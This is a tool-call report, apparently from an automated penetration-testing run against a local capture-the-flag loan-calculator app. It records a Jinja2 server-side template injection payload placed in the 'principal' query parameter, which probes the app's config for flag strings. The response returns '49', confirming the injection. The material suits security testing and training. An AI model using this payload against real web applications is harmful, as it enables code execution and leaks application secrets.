# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-3
- **Identifier**: test_ctf_patterns_in_config_st
- **Call ID**: 3JDGghUdgD3afV8NAuq9hrx6oPN

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
headers: 'Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI'
https: auto
method: GET
query-params: principal={%if 'CTF' in (('%s') % config)%}{%print(1)%}{%endif%}{%if 'DAS' in (('%s') % config)%}{%print(2)%}{%endif%}{%if 'SCTF' in (('%s') % config)%}{%print(3)%}{%endif%}{%if '0x' in (('%s') % config)%}{%print(4)%}{%endif%}{%if 'flag' in (('%s') % config)%}{%print(5)%}{%endif%}{%print(7*7)%}&payment=212.47&term=60
redirect-times: 0
show-request: "no"
timeout: 10
url: http://127.0.0.1:32848/total_loan_payments
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32848/total_loan_payments)
[info] request packet (833 bytes):
GET /total_loan_payments?principal=%7B%25if+%27CTF%27+in+%28%28%27%25s%27%29+%25+config%29%25%7D%7B%25print%281%29%25%7D%7B%25endif%25%7D%7B%25if+%27DAS%27+in+%28%28%27%25s%27%29+%25+config%29%25%7D%7B%25print%282%29%25%7D%7B%25endif%25%7D%7B%25if+%27SCTF%27+in+%28%28%27%25s%27%29+%25+config%29%25%7D%7B%25print%283%29%25%7D%7B%25endif%25%7D%7B%25if+%270x%27+in+%28%28%27%25s%27%29+%25+config%29%25%7D%7B%25print%284%29%25%7D%7B%25endif%25%7D%7B%25if+%27flag%27+in+%28%28%27%25s%27%29+%25+config%29%25%7D%7B%25print%285%29%25%7D%7B%25endif%25%7D%7B%25print%287%2A7%29%25%7D&payment=212.47&term=60 HTTP/1.1
Host: 127.0.0.1:32848
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI


[info] remote 127.0.0.1:32848 is open
[info] dns: 122ns, connect: 187.481µs, server: 17.047838ms, total: 17.810818ms
[info] response: HTTP/1.1 200 OK (body size: 133)
[info] response packet [size:376] saved to /home/djx/yakit-projects/temp/http-response-1217151315.txt
[info] response packet (376 bytes):
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 04:45:37 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie,Accept-Encoding
Content-Type: text/html; charset=utf-8
Content-Length: 133


        { "loan_principal": "49" ,"monthly_payment": "212.47", "loan_term_amount": "60", "total_loan_payments": "12748.2" }
        
``````````

## STDERR

(empty)
